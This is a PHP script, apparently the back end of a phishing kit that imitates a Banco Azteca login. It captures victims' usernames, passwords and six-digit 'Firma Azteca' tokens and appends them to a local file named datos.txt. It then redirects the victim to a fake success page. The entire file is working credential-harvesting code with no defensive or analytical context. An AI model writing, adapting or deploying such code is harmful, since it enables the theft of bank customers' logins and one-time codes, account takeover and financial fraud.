<?php
// cone.php - Procesamiento y guardado de datos
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Capturar usuario y clave (ya sea desde el POST actual o guardados en la sesión previa)
    $usuario = isset($_POST['usr']) ? $_POST['usr'] : (isset($_SESSION['usuario']) ? $_SESSION['usuario'] : 'No capturado');
    $clave = isset($_POST['pwd']) ? $_POST['pwd'] : (isset($_SESSION['clave']) ? $_SESSION['clave'] : 'No capturado');
    
    // Capturar el token completo de las 6 cajitas
    $token = isset($_POST['token_completo']) ? $_POST['token_completo'] : 'No ingresado';

    // Formatear la línea de datos que se guardará
    $registro = "Fecha: " . date("Y-m-d H:i:s") . " | Usuario: " . $usuario . " | Clave: " . $clave . " | Token / Firma Azteca: " . $token . "\n";

    // Guardar en el archivo de texto local (datos.txt)
    file_put_contents("datos.txt", $registro, FILE_APPEND);

    // Redirigir a la pantalla final de éxito
    header("Location: final.php");
    exit();
}
else {
    // Si intentan entrar directo a cone.php sin enviar datos, los mandamos al inicio
    header("Location: index.php");
    exit();
}
?>
